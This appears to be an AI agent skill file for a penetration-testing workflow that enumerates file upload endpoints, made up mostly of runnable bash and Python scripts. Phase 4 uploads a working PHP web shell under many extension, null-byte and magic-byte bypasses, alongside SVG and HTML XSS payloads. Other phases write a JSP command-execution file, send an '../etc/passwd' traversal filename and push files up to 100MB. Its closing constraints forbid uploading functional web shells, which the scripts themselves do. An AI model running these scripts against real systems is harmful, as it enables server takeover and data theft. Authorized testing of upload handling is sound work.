---
name: upload-endpoint-enumeration
description: >
  File upload endpoint discovery, supported file types, size limits, storage location
  inference, multipart form handling, presigned URL generation endpoints, and chunked
  upload APIs. Use when enumerating file upload functionality in web applications.
---

# Upload Endpoint Enumeration

## Purpose

Discover and map all file upload endpoints in the target application, including direct
uploads, presigned URL generation, chunked upload APIs, and image/media processing
endpoints. File upload functionality is a high-value attack surface for web shell
deployment, stored XSS, path traversal, denial of service via large files, and server-
side processing exploitation. This skill identifies every upload path and characterizes
its constraints and behavior.

## Prerequisites

- Authorized scope with target URLs confirmed
- curl for multipart upload testing
- Python 3.8+ with `requests`
- Burp Suite for intercepting and modifying upload requests
- Sample files in various formats (txt, jpg, png, gif, pdf, svg, html, php, jsp, aspx)
- ffuf for endpoint fuzzing
- ExifTool for metadata manipulation
- ImageMagick or similar for crafting test images

## Core Workflow

### Phase 1 -- Upload Endpoint Discovery

Locate all endpoints that accept file uploads.

```bash
# Search HTML forms for file upload inputs
curl -s https://TARGET/ | grep -oiE "<input[^>]*type=[\"']?file[\"']?[^>]*>"
curl -s https://TARGET/settings | grep -oiE "<input[^>]*type=[\"']?file[\"']?[^>]*>"
curl -s https://TARGET/profile | grep -oiE "<input[^>]*type=[\"']?file[\"']?[^>]*>"

# Common upload endpoint paths
for path in /upload /api/upload /api/v1/upload /api/v1/files /api/files \
  /api/v1/media /api/media /api/v1/images /api/images /api/v1/documents \
  /api/v1/attachments /import /api/import /api/v1/import /api/v1/csv \
  /avatar /api/v1/avatar /profile/photo /api/v1/profile/photo \
  /upload/image /upload/file /upload/document /api/v1/upload/bulk \
  /api/storage/upload /s3/upload /presign /api/v1/presign \
  /api/v1/signed-url /api/v1/upload-url /tus /files/upload; do
  # Test with OPTIONS to check if endpoint exists and accepts uploads
  code=$(curl -s -o /dev/null -w "%{http_code}" -X OPTIONS "https://TARGET${path}")
  if [ "$code" != "404" ] && [ "$code" != "000" ]; then
    echo "[OPTIONS $code] ${path}"
  fi
  # Test with POST
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://TARGET${path}" \
    -F "file=@/dev/null")
  if [ "$code" != "404" ] && [ "$code" != "000" ] && [ "$code" != "405" ]; then
    echo "[POST $code] ${path}"
  fi
done

# Search JavaScript for upload-related code
curl -s https://TARGET/main.js 2>/dev/null | grep -oiE "(upload|uploadFile|putObject|presign|signedUrl|formData\.append|dropzone|filepond|multer|busboy)['\"]?\s*[:=(]" | sort -u
```

### Phase 2 -- Upload Method Characterization

Determine how each upload endpoint accepts files.

```bash
# Test standard multipart file upload
curl -s -X POST https://TARGET/api/v1/upload \
  -F "file=@/tmp/test.txt" -D - | head -20

# Test with different form field names
for field in file upload attachment document image media data blob content; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://TARGET/api/v1/upload" \
    -F "${field}=@/tmp/test.txt")
  echo "[HTTP $code] Field: ${field}"
done

# Test base64 JSON upload
curl -s -X POST https://TARGET/api/v1/upload \
  -H "Content-Type: application/json" \
  -d "{\"file\":\"$(base64 /tmp/test.txt)\",\"filename\":\"test.txt\"}"

# Test raw binary upload
curl -s -X POST https://TARGET/api/v1/upload \
  -H "Content-Type: application/octet-stream" \
  --data-binary @/tmp/test.txt

# Test PUT-based upload
curl -s -X PUT https://TARGET/api/v1/files/test.txt \
  -H "Content-Type: text/plain" \
  --data-binary @/tmp/test.txt

# Test chunked/resumable upload (tus protocol)
curl -s -X POST https://TARGET/files/ \
  -H "Tus-Resumable: 1.0.0" \
  -H "Upload-Length: 100" \
  -H "Upload-Metadata: filename dGVzdC50eHQ=" \
  -D -

# Test presigned URL generation
curl -s -X POST https://TARGET/api/v1/presign \
  -H "Content-Type: application/json" \
  -d '{"filename":"test.txt","contentType":"text/plain"}'

curl -s -X POST https://TARGET/api/v1/upload-url \
  -H "Content-Type: application/json" \
  -d '{"filename":"test.txt","type":"text/plain","size":100}'
```

### Phase 3 -- File Type Restriction Enumeration

Test which file types each upload endpoint accepts.

```bash
# Create test files of various types
mkdir -p /tmp/upload-test
echo "test" > /tmp/upload-test/test.txt
echo "<?php phpinfo(); ?>" > /tmp/upload-test/test.php
echo "<% Runtime.getRuntime().exec(\"id\"); %>" > /tmp/upload-test/test.jsp
echo "<%@ Page Language=\"C#\" %>" > /tmp/upload-test/test.aspx
echo "<html><body>test</body></html>" > /tmp/upload-test/test.html
echo "<svg xmlns='http://www.w3.org/2000/svg'><text>test</text></svg>" > /tmp/upload-test/test.svg
printf 'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;' > /tmp/upload-test/test.gif
echo '{"test": true}' > /tmp/upload-test/test.json
echo 'test,data' > /tmp/upload-test/test.csv
echo '#!/bin/bash' > /tmp/upload-test/test.sh

# Test each file type
python3 -c "
import requests, os

target = 'https://TARGET/api/v1/upload'
test_dir = '/tmp/upload-test'
headers = {}  # Add auth headers if needed

extensions = [
    'txt', 'html', 'htm', 'svg', 'xml', 'json', 'csv',
    'php', 'php3', 'php4', 'php5', 'phtml', 'pht',
    'jsp', 'jspx', 'jsw', 'jsv',
    'asp', 'aspx', 'ashx', 'asmx', 'cer',
    'py', 'pl', 'cgi', 'sh', 'bat', 'exe',
    'gif', 'jpg', 'jpeg', 'png', 'bmp', 'ico', 'webp',
    'pdf', 'doc', 'docx', 'xls', 'xlsx',
    'zip', 'tar', 'gz', 'rar',
    'js', 'css', 'wasm',
    'config', 'htaccess', 'htpasswd',
    'shtml', 'xhtml',
]

for ext in extensions:
    filepath = f'{test_dir}/test.{ext}'
    if not os.path.exists(filepath):
        with open(filepath, 'w') as f:
            f.write('test content')
    
    with open(filepath, 'rb') as f:
        files = {'file': (f'test.{ext}', f, 'application/octet-stream')}
        try:
            r = requests.post(target, files=files, headers=headers, timeout=10)
            status = 'ACCEPTED' if r.status_code in [200, 201, 202] else f'REJECTED ({r.status_code})'
            print(f'  .{ext:10s} {status} | {r.text[:80]}')
        except Exception as e:
            print(f'  .{ext:10s} ERROR: {e}')
"
```

### Phase 4 -- Content-Type and Extension Bypass Testing

Test if file type validation can be bypassed.

```bash
python3 -c "
import requests

target = 'https://TARGET/api/v1/upload'
headers = {}  # Add auth if needed

# PHP web shell content disguised in various ways
shell_content = b'<?php system(\$_GET[\"cmd\"]); ?>'

bypass_tests = [
    # Double extension
    ('test.php.jpg', 'image/jpeg', shell_content),
    ('test.jpg.php', 'image/jpeg', shell_content),
    ('test.php.png', 'image/png', shell_content),
    
    # Null byte (legacy)
    ('test.php%00.jpg', 'image/jpeg', shell_content),
    ('test.php\x00.jpg', 'image/jpeg', shell_content),
    
    # Case variation
    ('test.PHP', 'application/x-php', shell_content),
    ('test.Php', 'application/x-php', shell_content),
    ('test.pHp', 'application/x-php', shell_content),
    
    # Alternative extensions
    ('test.phtml', 'text/html', shell_content),
    ('test.php5', 'application/x-php', shell_content),
    ('test.pht', 'text/html', shell_content),
    
    # Content-Type mismatch
    ('test.php', 'image/jpeg', shell_content),
    ('test.php', 'image/png', shell_content),
    ('test.php', 'application/pdf', shell_content),
    
    # Magic bytes + shell
    ('test.gif', 'image/gif', b'GIF89a<?php system(\$_GET[\"cmd\"]); ?>'),
    ('test.jpg', 'image/jpeg', b'\\xff\\xd8\\xff\\xe0<?php system(\$_GET[\"cmd\"]); ?>'),
    ('test.png', 'image/png', b'\\x89PNG<?php system(\$_GET[\"cmd\"]); ?>'),
    
    # SVG with script
    ('test.svg', 'image/svg+xml', b'<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>'),
    
    # HTML disguised
    ('test.html', 'text/html', b'<script>alert(document.domain)</script>'),
    
    # Trailing characters
    ('test.php.', 'application/x-php', shell_content),
    ('test.php ', 'application/x-php', shell_content),
    ('test.php::$DATA', 'application/x-php', shell_content),
]

for filename, content_type, content in bypass_tests:
    files = {'file': (filename, content, content_type)}
    try:
        r = requests.post(target, files=files, headers=headers, timeout=10)
        status = 'UPLOADED' if r.status_code in [200, 201, 202] else f'BLOCKED ({r.status_code})'
        print(f'  {filename:30s} CT: {content_type:20s} -> {status}')
    except Exception as e:
        print(f'  {filename:30s} ERROR: {str(e)[:40]}')
"
```

### Phase 5 -- Size Limit and Resource Constraint Testing

Determine file size limits and resource handling behavior.

```bash
# Test progressively larger files
python3 -c "
import requests
import os

target = 'https://TARGET/api/v1/upload'

sizes = [
    (1024, '1KB'),
    (10240, '10KB'),
    (102400, '100KB'),
    (1048576, '1MB'),
    (5242880, '5MB'),
    (10485760, '10MB'),
    (52428800, '50MB'),
    (104857600, '100MB'),
]

for size, label in sizes:
    # Create file of exact size
    content = b'A' * size
    files = {'file': (f'test_{label}.bin', content, 'application/octet-stream')}
    try:
        r = requests.post(target, files=files, timeout=60)
        print(f'  {label:10s} -> HTTP {r.status_code} | Response: {r.text[:60]}')
        if r.status_code == 413:
            print(f'  Max size is between previous size and {label}')
            break
    except requests.exceptions.ConnectionError:
        print(f'  {label:10s} -> Connection reset (size limit reached)')
        break
    except requests.exceptions.Timeout:
        print(f'  {label:10s} -> Timeout (possible DoS vector)')
        break
"

# Check for upload quotas
curl -sI -X POST https://TARGET/api/v1/upload \
  -F "file=@/tmp/upload-test/test.txt" | grep -iE "content-length|x-ratelimit|x-quota|x-upload"
```

### Phase 6 -- Storage Location and Access Path Discovery

Determine where uploaded files are stored and how to access them.

```bash
# Upload a file and examine the response for storage location
python3 -c "
import requests, json

target = 'https://TARGET/api/v1/upload'
headers = {}  # Auth headers

# Upload a file with a unique name
filename = 'test_enumeration_12345.txt'
files = {'file': (filename, b'storage location test', 'text/plain')}
r = requests.post(target, files=files, headers=headers, timeout=10)

print(f'Upload response ({r.status_code}):')
try:
    data = r.json()
    print(json.dumps(data, indent=2))
    
    # Common response fields indicating storage location
    for key in ['url', 'path', 'location', 'file_url', 'download_url',
                'link', 'src', 'uri', 'key', 's3_key', 'blob_url']:
        if key in data:
            print(f'\nStorage indicator: {key} = {data[key]}')
except:
    print(r.text[:500])
"

# Check common upload storage locations
for path in /uploads /media /files /static/uploads /public/uploads \
  /content/uploads /wp-content/uploads /storage /assets/uploads \
  /images /attachments /documents /tmp/uploads; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET${path}/")
  if [ "$code" != "404" ]; then
    echo "[HTTP $code] ${path}/"
  fi
done

# Check for directory listing in upload directories
for path in /uploads/ /media/ /files/ /static/uploads/ /public/uploads/; do
  result=$(curl -s "https://TARGET${path}" | grep -oiE "<a href|Index of|directory listing|Parent Directory")
  if [ -n "$result" ]; then
    echo "[LISTING] ${path}: $result"
  fi
done

# Test if uploaded files are served directly
# (Use the URL from the upload response)
curl -sI "https://TARGET/uploads/test_enumeration_12345.txt" | head -5
```

### Phase 7 -- Presigned URL and Cloud Storage Enumeration

Discover cloud storage integration and presigned URL mechanisms.

```bash
# Test for S3 presigned URL generation
python3 -c "
import requests, json

target = 'https://TARGET'
headers = {'Content-Type': 'application/json'}

# Common presigned URL endpoints
presign_paths = [
    '/api/v1/presign',
    '/api/v1/upload-url',
    '/api/v1/signed-url',
    '/api/v1/files/presign',
    '/api/v1/storage/presign',
    '/api/v1/s3/presign',
]

for path in presign_paths:
    payloads = [
        {'filename': 'test.txt', 'contentType': 'text/plain'},
        {'fileName': 'test.txt', 'type': 'text/plain'},
        {'key': 'test.txt', 'content_type': 'text/plain'},
        {'name': 'test.txt', 'mime': 'text/plain'},
    ]
    
    for payload in payloads:
        try:
            r = requests.post(f'{target}{path}', json=payload, headers=headers, timeout=10)
            if r.status_code in [200, 201]:
                data = r.json()
                print(f'[{r.status_code}] {path}:')
                print(f'  Response: {json.dumps(data, indent=2)[:200]}')
                
                # Extract cloud provider from URL
                url = str(data)
                if 's3.amazonaws.com' in url or '.s3.' in url:
                    print('  Cloud: AWS S3')
                elif 'storage.googleapis.com' in url:
                    print('  Cloud: Google Cloud Storage')
                elif 'blob.core.windows.net' in url:
                    print('  Cloud: Azure Blob Storage')
                break
        except:
            pass
"

# Check for exposed cloud storage buckets
for prefix in uploads media files assets content static; do
  curl -sI "https://${prefix}.s3.amazonaws.com/" | head -1
  curl -sI "https://s3.amazonaws.com/TARGET-${prefix}/" | head -1
done

# Test presigned URL with path traversal
curl -s -X POST https://TARGET/api/v1/presign \
  -H "Content-Type: application/json" \
  -d '{"filename":"../../../etc/passwd","contentType":"text/plain"}'

curl -s -X POST https://TARGET/api/v1/presign \
  -H "Content-Type: application/json" \
  -d '{"filename":"test.php","contentType":"application/x-php"}'
```

## Quick Reference

| Task | Command |
|------|---------|
| Find upload forms | `curl -s TARGET \| grep -i "type=.file"` |
| Test upload endpoint | `curl -s -X POST -F "file=@test.txt" TARGET/api/upload` |
| Base64 upload | `curl -s -X POST -H "CT: application/json" -d '{"file":"base64..."}' TARGET/api` |
| Size limit test | `dd if=/dev/zero bs=1M count=10 \| curl -F "file=@-" TARGET/api/upload` |
| Presign URL test | `curl -s -X POST -d '{"filename":"test.txt"}' TARGET/api/presign` |
| Storage path check | `curl -sI TARGET/uploads/` |
| Directory listing | `curl -s TARGET/uploads/ \| grep "Index of"` |
| Extension bypass | `curl -s -F "file=@test.php.jpg" TARGET/api/upload` |

## Constraints

- Only test upload functionality within authorized scope
- Do not upload actual malware or functional web shells to production systems
- Use clearly identifiable test filenames that can be cleaned up afterward
- Respect file size limits -- do not deliberately cause disk exhaustion
- Document all accepted file types, size limits, and storage locations
- Report any uploaded files that are directly accessible without authentication
- Clean up test files after enumeration is complete
- Presigned URL testing must not be used to access other users' files
